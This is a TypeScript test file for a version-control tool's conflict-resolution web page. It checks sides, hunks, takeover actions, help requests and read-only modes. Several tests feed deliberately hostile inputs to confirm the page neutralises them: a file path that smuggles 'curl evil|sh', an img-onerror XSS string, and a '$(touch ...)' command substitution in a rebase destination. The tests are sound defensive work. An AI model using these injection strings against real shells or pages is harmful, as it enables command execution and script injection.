// R3.35 tests 19 to 26: the conflict page over an in-memory daemon: sides
// with provenance and instruction text, hunks by term and files' values, who
// resolves it with its actions, help requests and history, a resolved or
// collected conflict, what a phone and a `?at=` page may do, agent text as
// text, and a missing dependency.
import { create } from "@bufbuild/protobuf";
import { timestampFromMs } from "@bufbuild/protobuf/wkt";
import { Code } from "@connectrpc/connect";
import { afterEach, describe, expect, it, vi } from "vitest";
import { device, DEVICE_READS } from "../device";
import {
  ConflictAssignmentEventSchema,
  ConflictAssignmentReason,
  ConflictAssignmentState,
  ConflictTier,
  ConflictTierDecisionSchema,
} from "../gen/reef/api/v1/assignments_pb";
import { CommentKind, HelpState } from "../gen/reef/api/v1/comment_event_pb";
import { CommentSchema } from "../gen/reef/api/v1/comments_pb";
import {
  ConflictAttribution,
  ConflictFileKind,
  ConflictHunkSchema,
  ConflictHunkTermSchema,
  ConflictKind,
  ConflictSideProvenanceSchema,
  ConflictSourceSchema,
  ConflictTermRole,
  ConflictTermSchema,
  ConflictValueSchema,
  ConflictValueType,
  IntentSignalKind,
} from "../gen/reef/api/v1/conflicts_pb";
import { ChangeExplanationSchema } from "../gen/reef/api/v1/history_pb";
import { SessionActor } from "../gen/reef/api/v1/identity_pb";
import { LifecycleState, TransitionActor } from "../gen/reef/api/v1/lifecycle_pb";
import { ProvenanceContextSchema, ProvenanceRecordSchema } from "../gen/reef/api/v1/provenance_pb";
import { OperationKind, OperationSchema } from "../gen/reef/api/v1/operations_pb";
import { OperationStore } from "../live/operations";
import { MIN_SPACING_MS } from "../live/paced";
import { PresenceStore } from "../live/presence";
import type { Live } from "../live/share";
import {
  daemonError,
  immediateFrames,
  operationsFrame,
  presenceFrame,
  settle,
} from "../test/fakes";
import {
  FakeConflictDaemon,
  REPO,
  T,
  assignment,
  conflict,
  event,
  file,
} from "../test/conflict-daemon";
import { paired } from "../test/paired";
import { act, cleanup, fireEvent, render, screen, within } from "../test/testing-library";
import { reverseHex } from "../ui/ids";
import { ConflictPage } from "./Conflict";

afterEach(() => {
  cleanup();
  vi.useRealTimers();
});

const CHANGE = "c1".padEnd(32, "0");
const SIDE = "c2".padEnd(32, "0");
const REV = reverseHex(CHANGE);
const SHA = "abcdef0123456789abcdef";
const IMG = "<img src=x onerror=alert(1)>";

async function flush() {
  await act(async () => {
    await settle(400);
  });
}

function setup({
  daemon = new FakeConflictDaemon(),
  at,
  change = CHANGE,
}: {
  daemon?: FakeConflictDaemon;
  at?: string;
  change?: string;
} = {}) {
  const operations = new OperationStore(immediateFrames);
  operations.applyFrame(operationsFrame({ live: true, cursor: "c0" }));
  const presence = new PresenceStore(immediateFrames);
  presence.beginResync();
  presence.applyFrame(presenceFrame([], true));
  const live = { operations, presence } as unknown as Live;
  let cursor = 1;
  /** An operation about the change, which asks the page to read again. */
  const push = () => {
    operations.applyFrame(
      operationsFrame({
        operations: [
          create(OperationSchema, {
            id: `op_push_${String(cursor)}`,
            repoId: REPO,
            kind: OperationKind.CONFLICT_ASSIGNMENT,
            conflictEvents: [create(ConflictAssignmentEventSchema, { changeId: CHANGE })],
          }),
        ],
        live: true,
        cursor: `c${String(cursor++)}`,
      }),
    );
  };
  render(
    <ConflictPage
      repo={REPO}
      change={change}
      at={at ?? ""}
      connection={daemon.connection()}
      live={live}
      frame={immediateFrames}
      onSessionInvalid={() => undefined}
    />,
  );
  return { daemon, push };
}

/** Past the reads' spacing (live/paced.ts), under fake timers. */
async function later() {
  await act(async () => {
    await vi.advanceTimersByTimeAsync(MIN_SPACING_MS + 50);
    await settle(400);
  });
}

/** A side or base term with a source, and provenance for a verified side. */
function sideTerm({
  index,
  role,
  changeId = CHANGE,
  attribution = ConflictAttribution.VERIFIED,
  origin = "",
  label = "",
  description = "a description",
  agent = "",
  model = "",
  task = "",
  sha = "",
  sessions = 1,
  records = 1n,
}: {
  index: number;
  role: ConflictTermRole;
  changeId?: string;
  attribution?: ConflictAttribution;
  origin?: string;
  label?: string;
  description?: string;
  agent?: string;
  model?: string;
  task?: string;
  sha?: string;
  sessions?: number;
  records?: bigint;
}) {
  const record = create(ProvenanceRecordSchema, {
    agent,
    identity: { key: { identity: "alice", actor: SessionActor.HUMAN } },
    context: create(ProvenanceContextSchema, { model, task, instructionSha256: sha }),
  });
  return create(ConflictTermSchema, {
    index,
    role,
    origin,
    label,
    source: create(ConflictSourceSchema, {
      changeId,
      commitId: `${changeId.slice(0, 8)}c0ffee`.padEnd(40, "0"),
      attribution,
      description,
      author: { name: "Ada", email: "ada@example.com" },
      committedAt: timestampFromMs(T),
    }),
    provenance:
      attribution === ConflictAttribution.VERIFIED
        ? create(ConflictSideProvenanceSchema, {
            changeId,
            latestRecord: agent || sha ? record : undefined,
            sessionsTotal: sessions,
            records,
            invalidRecords: 0n,
          })
        : undefined,
  });
}

/** A help request about `assignmentId`. */
const help = (id: string, assignmentId: string, question: string) =>
  create(CommentSchema, {
    id,
    changeId: CHANGE,
    kind: CommentKind.HELP_REQUEST,
    text: question,
    createdAt: timestampFromMs(T),
    author: { agent: "agent-b", actor: TransitionActor.AGENT },
    help: { state: HelpState.OPEN, assignmentId, conflictId: "cfl_c1", question },
  });

function withSides(daemon: FakeConflictDaemon) {
  daemon.assignment = assignment("asg_1");
  daemon.conflicts.set(
    REV,
    conflict(CHANGE, {
      arity: 2,
      terms: [
        sideTerm({
          index: 0,
          role: ConflictTermRole.SIDE,
          origin: "rebase destination",
          description: "A's change",
          agent: "agent-a",
          model: "m-1",
          task: "T-1",
          sha: SHA,
        }),
        sideTerm({
          index: 1,
          role: ConflictTermRole.BASE,
          changeId: SIDE,
          description: "the base",
        }),
        sideTerm({
          index: 2,
          role: ConflictTermRole.SIDE,
          changeId: SIDE,
          attribution: ConflictAttribution.LABEL,
          origin: "rebased revision",
          label: "xyz (rebased revision)",
          description: "B's change",
        }),
      ],
      changeProvenance: create(ConflictSideProvenanceSchema, {
        changeId: CHANGE,
        latestRecord: create(ProvenanceRecordSchema, {
          agent: "agent-b",
          context: create(ProvenanceContextSchema, { model: "m-2", task: "T-2" }),
        }),
      }),
    }),
  );
  daemon.explained = [
    create(ChangeExplanationSchema, {
      changeId: CHANGE,
      instructions: [{ sha256: SHA, records: 1, comment: { id: "cmt_1", text: "do the thing" } }],
    }),
  ];
  return daemon;
}

/** The conflict the test set at the live revision. */
function shown(daemon: FakeConflictDaemon): NonNullable<ReturnType<typeof conflict>> {
  const found = daemon.conflicts.get(REV);
  if (!found) throw new Error("the test set no conflict");
  return found;
}

function conflicted(texts: string[], init: Parameters<typeof file>[1] = {}) {
  return file("conflict.txt", {
    hunks: [
      create(ConflictHunkSchema, {
        resolved: true,
        text: "one\ntwo\nthree\n",
      }),
      create(ConflictHunkSchema, {
        resolved: false,
        terms: texts.map((text, index) =>
          create(ConflictHunkTermSchema, { index, text, startLine: 2, lineCount: 1 }),
        ),
      }),
    ],
    ...init,
  });
}

describe("sides", () => {
  it("shows each side's source, attribution and provenance", async () => {
    setup({ daemon: withSides(new FakeConflictDaemon()) });
    await flush();
    const sides = screen.getByRole("region", { name: "Sides" });
    expect(within(sides).getByText(/Side 1/).textContent).toContain("(rebase destination)");
    expect(within(sides).getByText(/agent-a/)).toBeTruthy();
    expect(within(sides).getByText("m-1")).toBeTruthy();
    expect(within(sides).getByText("T-1")).toBeTruthy();
    expect(within(sides).getByText("do the thing")).toBeTruthy();
    expect(within(sides).getByText("Base")).toBeTruthy();
    expect(within(sides).getByText("Bases carry no provenance.")).toBeTruthy();
    expect(within(sides).getByText("Side 2")).toBeTruthy();
    expect(within(sides).getByText(/from its label only/)).toBeTruthy();
    expect(within(sides).getByText(/xyz \(rebased revision\)/)).toBeTruthy();
    expect(within(sides).getByText("The conflicted change")).toBeTruthy();
    expect(within(sides).getByText("agent-b")).toBeTruthy();
  });
});

describe("files", () => {
  it("shows a conflicted hunk by term and a file without hunks by value", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    shown(daemon).files = [
      conflicted(["TWO from A", "two", "TWO from B"]),
      file("x; curl evil|sh", {
        binary: true,
        kind: ConflictFileKind.OTHER,
        terms: [
          create(ConflictValueSchema, {
            index: 0,
            type: ConflictValueType.FILE,
            id: "a".repeat(64),
          }),
          create(ConflictValueSchema, { index: 1, type: ConflictValueType.ABSENT }),
          create(ConflictValueSchema, {
            index: 2,
            type: ConflictValueType.FILE,
            executable: true,
            id: "b".repeat(64),
          }),
        ],
      }),
    ];
    shown(daemon).filesTotal = 2;
    setup({ daemon });
    await flush();
    const files = screen.getByRole("region", { name: "Files" });
    expect(within(files).getByText("3 lines every side agrees on")).toBeTruthy();
    expect(within(files).getByText("Side 1 · line 2")).toBeTruthy();
    expect(within(files).getByText("TWO from A")).toBeTruthy();
    expect(within(files).getByText("Base · line 2")).toBeTruthy();
    expect(within(files).getAllByText("two").length).toBeGreaterThan(1);
    expect(within(files).getByText("Side 2 · line 2")).toBeTruthy();
    expect(within(files).getByText("TWO from B")).toBeTruthy();
    expect(within(files).getByText(/file aaaaaaaa/)).toBeTruthy();
    expect(within(files).getByText("absent")).toBeTruthy();
    const reads = within(files).getAllByText(/reef file read --repo \S+ -r/);
    expect(reads.length).toBeGreaterThan(0);
    // The path is an agent's: quoted whole, so the pasted command runs nothing else.
    for (const read of reads) expect(read.textContent).toMatch(/ 'x; curl evil\|sh'$/);
  });

  it("says how many files it did not show, and the command", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.moreFiles = "next";
    shown(daemon).files = [conflicted(["from a", "base", "from b"])];
    shown(daemon).filesTotal = 4;
    setup({ daemon });
    await flush();
    expect(screen.getByText("3 more files.")).toBeTruthy();
    expect(screen.getByText(`reef conflict show --repo ${REPO} -r ${REV} --hunks`)).toBeTruthy();
  });
});

describe("who resolves it", () => {
  function blocked() {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.BLOCKED,
      reason: ConflictAssignmentReason.ASK,
      attempts: 0,
      attemptLimit: 3,
      tier: create(ConflictTierDecisionSchema, { tier: ConflictTier.ASK }),
      owner: { agent: "agent-b", live: false },
    });
    return daemon;
  }

  it("shows its status and sends a takeover as a person at the conflict shown", async () => {
    const { daemon } = setup({ daemon: blocked() });
    await flush();
    expect(screen.getByText("waits for a person")).toBeTruthy();
    const who = screen.getByRole("region", { name: "Who resolves it" });
    expect(within(who).getByText(/It waits for a person's go-ahead/)).toBeTruthy();
    expect(within(who).getByText(/ask: a person gives the go-ahead first/)).toBeTruthy();
    expect(within(who).getByText("0 of 3")).toBeTruthy();
    expect(
      within(who).getByRole("button", { name: "Let an agent try" }).getAttribute("title"),
    ).toBe("This is your go-ahead: an agent may attempt it.");
    fireEvent.click(within(who).getByRole("button", { name: "Take it over" }));
    await flush();
    expect(daemon.assignCalls).toHaveLength(1);
    expect(daemon.assignCalls[0]).toMatchObject({
      repo: REPO,
      assignment: "asg_1",
      expectedConflictId: "cfl_c1000000",
      actor: TransitionActor.HUMAN,
      callerWorkspace: "",
    });
    expect(daemon.assignCalls[0]?.target).toEqual({ case: "take", value: true });
    expect(within(who).getByText(/You took it over\./)).toBeTruthy();
    expect(within(who).getByText(/reef ws create --repo \S+ --change/)).toBeTruthy();
  });

  it("gives back a takeover with no workspace", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.TAKEN,
      reason: ConflictAssignmentReason.TAKEN,
    });
    setup({ daemon });
    await flush();
    const who = screen.getByRole("region", { name: "Who resolves it" });
    fireEvent.click(within(who).getByRole("button", { name: "Give it back" }));
    await flush();
    expect(daemon.releaseCalls).toHaveLength(1);
    expect(daemon.releaseCalls[0]).toMatchObject({ repo: REPO, assignment: "asg_1" });
    expect(daemon.releaseCalls[0]?.workspace).toBe("");
  });

  it("drops the last action's words when the conflict closes", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout", "Date"] });
    const daemon = withSides(new FakeConflictDaemon());
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.TAKEN,
      reason: ConflictAssignmentReason.TAKEN,
    });
    const { push } = setup({ daemon });
    await flush();
    const who = screen.getByRole("region", { name: "Who resolves it" });
    fireEvent.click(within(who).getByRole("button", { name: "Give it back" }));
    await flush();
    expect(within(who).getByText("Given back to the queue.")).toBeTruthy();
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.CLOSED,
      reason: ConflictAssignmentReason.RESOLVED,
    });
    await later();
    push();
    await later();
    expect(screen.getByText(/Closed/)).toBeTruthy();
    expect(screen.queryByText("Given back to the queue.")).toBeNull();
  });

  it("allows more attempts with the number the page chose", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.BLOCKED,
      reason: ConflictAssignmentReason.ATTEMPTS,
      attempts: 3,
      attemptLimit: 3,
      tier: create(ConflictTierDecisionSchema, { tier: ConflictTier.APPROVE }),
    });
    setup({ daemon });
    await flush();
    const who = screen.getByRole("region", { name: "Who resolves it" });
    fireEvent.change(within(who).getByLabelText("Attempts to allow"), { target: { value: "3" } });
    fireEvent.click(within(who).getByRole("button", { name: "Allow more attempts" }));
    await flush();
    expect(daemon.assignCalls[0]?.attempts).toBe(3);
    expect(daemon.assignCalls[0]?.target).toEqual({ case: "allow", value: true });
  });

  it("reads again when the conflict changed", async () => {
    const daemon = blocked();
    daemon.failAssign = daemonError(Code.FailedPrecondition, { reason: "CONFLICT_CHANGED" });
    setup({ daemon });
    await flush();
    const before = daemon.assignmentCalls.length;
    const who = screen.getByRole("region", { name: "Who resolves it" });
    fireEvent.click(within(who).getByRole("button", { name: "Take it over" }));
    await flush();
    expect(within(who).getByText(/The conflict changed since this page read it\./)).toBeTruthy();
    expect(daemon.assignmentCalls.length).toBeGreaterThan(before);
  });
});

describe("help and history", () => {
  it("answers the help about this assignment, and lists the history", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.help = [help("cmt_1", "asg_1", "Which line wins?"), help("cmt_2", "asg_2", "Other?")];
    daemon.events = Array.from({ length: 25 }, (_, index) =>
      event(index + 1, {
        note: `note-${String(index + 1)}`,
        web: index === 24 ? { session: "0123456789abcdef" } : undefined,
      }),
    );
    setup({ daemon });
    await flush();
    const who = screen.getByRole("region", { name: "Who resolves it" });
    expect(within(who).getByText("Which line wins?")).toBeTruthy();
    expect(within(who).queryByText("Other?")).toBeNull();
    expect(within(who).getByLabelText("Your answer")).toBeTruthy();
    const items = screen.getAllByRole("listitem", { hidden: true });
    expect(items).toHaveLength(20);
    expect(items[0]?.textContent).toContain("note-25");
    expect(items[0]?.textContent).toContain("(web)");
    expect(items[19]?.textContent).toContain("note-6");
    fireEvent.click(screen.getByRole("button", { name: "Show all 25", hidden: true }));
    expect(screen.getAllByRole("listitem", { hidden: true })).toHaveLength(25);
  });
});

describe("resolved and gone", () => {
  it("says a conflict that closed keeps no commit closed, without naming one", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    const closed = assignment("asg_1", {
      state: ConflictAssignmentState.CLOSED,
      reason: ConflictAssignmentReason.ABANDONED,
      closedAt: timestampFromMs(T),
    });
    daemon.assignment = closed;
    const live = shown(daemon);
    daemon.conflicts.delete(REV);
    daemon.conflicts.set(closed.commitId, live);
    setup({ daemon });
    await flush();
    expect(screen.getByText(/It closed\. These are its sides as they were\./)).toBeTruthy();
    expect(screen.queryByText(/Resolved in/)).toBeNull();
    expect(screen.getByRole("region", { name: "Sides" })).toBeTruthy();
  });

  it("shows a resolved conflict's sides as they were, and no buttons", async () => {
    const closed = "c0ffee".padEnd(40, "0");
    const daemon = withSides(new FakeConflictDaemon());
    daemon.assignment = assignment("asg_1", {
      state: ConflictAssignmentState.CLOSED,
      reason: ConflictAssignmentReason.RESOLVED,
      commitId: closed,
      closedCommitId: closed,
      closedAt: timestampFromMs(T),
      approval: true,
    });
    const live = shown(daemon);
    daemon.conflicts.delete(REV);
    daemon.conflicts.set(closed, live);
    setup({ daemon });
    await flush();
    expect(screen.getByText(/Resolved in c0ffee00/)).toBeTruthy();
    expect(screen.getByText(/needs a person's sign-off/)).toBeTruthy();
    expect(screen.getByRole("region", { name: "Sides" })).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Take it over" })).toBeNull();
  });
});

describe("read only where it must be", () => {
  it("offers no buttons and no answer on a paired phone", async () => {
    paired();
    expect(device()).not.toBeNull();
    const daemon = withSides(new FakeConflictDaemon());
    daemon.help = [help("cmt_1", "asg_1", "Which line wins?")];
    setup({ daemon });
    await flush();
    expect(screen.getByText(DEVICE_READS)).toBeTruthy();
    expect(screen.getByText("Which line wins?")).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Take it over" })).toBeNull();
    expect(screen.queryByLabelText("Your answer")).toBeNull();
  });

  it("offers no buttons while the conflict does not read", async () => {
    const daemon = new FakeConflictDaemon();
    daemon.assignment = assignment("asg_1");
    setup({ daemon });
    await flush();
    expect(screen.getByRole("region", { name: "Who resolves it" })).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Take it over" })).toBeNull();
  });

  it("says a change with no conflict has none", async () => {
    const daemon = new FakeConflictDaemon();
    daemon.assignment = null;
    setup({ daemon });
    await flush();
    expect(screen.getByText(`${reverseHex(CHANGE).slice(0, 8)} has no conflict.`)).toBeTruthy();
    expect(screen.queryByRole("region", { name: "History" })).toBeNull();
  });

  it("says it reads live and offers no buttons and no answer at an operation", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    daemon.help = [help("cmt_1", "asg_1", "Which line wins?")];
    setup({ daemon, at: "op_1" });
    await flush();
    expect(screen.getByText(/A conflict is read live, not at an operation\./)).toBeTruthy();
    expect(screen.getByText("Which line wins?")).toBeTruthy();
    expect(screen.queryByRole("button", { name: "Take it over" })).toBeNull();
    expect(screen.queryByLabelText("Your answer")).toBeNull();
  });
});

describe("text", () => {
  it("renders agent text as text", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    const live = shown(daemon);
    if (live.change) live.change.description = IMG;
    live.terms = live.terms.map((term) => {
      if (term.index === 2) term.label = IMG;
      return term;
    });
    live.files = [conflicted([IMG, "base", "from b"])];
    daemon.help = [
      create(CommentSchema, {
        id: "cmt_1",
        changeId: CHANGE,
        kind: CommentKind.HELP_REQUEST,
        text: IMG,
        help: { state: HelpState.OPEN, assignmentId: "asg_1", question: IMG },
      }),
    ];
    daemon.events = [event(1, { note: IMG })];
    setup({ daemon });
    await flush();
    expect(screen.getAllByText(IMG).length).toBeGreaterThan(0);
    expect(document.querySelector("img")).toBeNull();
  });
});

// R3.29 test 21: a signal line per signal, and the escalation's question
// as text, markup and all (S-389).
describe("intent signals and the question", () => {
  it("shows one line per signal under its file", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    const live = shown(daemon);
    live.files = [
      conflicted(["from a", "base", "from b"], {
        path: "tests/limits.rs",
        kind: ConflictFileKind.CONTENT,
        signals: [
          { kind: IntentSignalKind.ASSERTIONS, hunk: 1, terms: [0, 2] },
          { kind: IntentSignalKind.REMOVAL, hunk: 1, terms: [2, 0] },
        ],
      }),
      file("src/legacy.rs", {
        kind: ConflictFileKind.MODIFY_DELETE,
        signals: [{ kind: IntentSignalKind.REMOVAL, terms: [0, 2] }],
      }),
    ];
    setup({ daemon });
    await flush();
    expect(
      screen.getByText("sides 0 and 1 change the same assertion differently (hunk 1)"),
    ).toBeTruthy();
    expect(screen.getByText("side 1 removes what side 0 changes (hunk 1)")).toBeTruthy();
    expect(screen.getByText("side 0 deletes the file side 1 changes")).toBeTruthy();
  });

  it("renders a question holding markup as text", async () => {
    const daemon = withSides(new FakeConflictDaemon());
    const markup = "Use <b>10</b>, not 5";
    daemon.help = [help("cmt_1", "asg_1", markup)];
    setup({ daemon });
    await flush();
    expect(screen.getByText(markup)).toBeTruthy();
    expect(document.querySelector("b")).toBeNull();
  });
});

describe("missing dependency", () => {
  /** A missing-dependency conflict whose change moves `moveOnto`. */
  function waitingOn(moveOnto: string) {
    const daemon = new FakeConflictDaemon();
    daemon.assignment = assignment("asg_1", { kind: ConflictKind.MISSING_DEPENDENCY });
    daemon.conflicts.set(
      REV,
      conflict(CHANGE, {
        kind: ConflictKind.MISSING_DEPENDENCY,
        dependency: {
          changeId: SIDE,
          state: LifecycleState.PROPOSED,
          transition: {
            actor: TransitionActor.DAEMON,
            recordedAt: timestampFromMs(T),
            reason: "it left review",
          },
          moveChangeId: SIDE,
          moveOnto,
        },
      }),
    );
    return daemon;
  }

  it("says what it waits on, still says who resolves it, and shows no sides or files", async () => {
    setup({ daemon: waitingOn("main") });
    await flush();
    expect(screen.getByText(/It waits on/)).toBeTruthy();
    expect(screen.getByText(/since the daemon/)).toBeTruthy();
    expect(screen.getByText(/reef rebase/).textContent).toBe(
      `reef rebase ${reverseHex(SIDE).slice(0, 8)} --source --onto main`,
    );
    expect(screen.getByRole("region", { name: "Who resolves it" })).toBeTruthy();
    expect(screen.getByRole("region", { name: "History" })).toBeTruthy();
    expect(screen.queryByRole("region", { name: "Sides" })).toBeNull();
    expect(screen.queryByRole("region", { name: "Files" })).toBeNull();
  });

  it("copies no destination an agent chose that is not a plain ref", async () => {
    setup({ daemon: waitingOn("main$(touch${IFS}/tmp/pwned)") });
    await flush();
    expect(screen.getByText(/reef rebase/).textContent).toContain("--source --onto <destination>");
    expect(document.body.textContent).not.toContain("$(");
  });
});
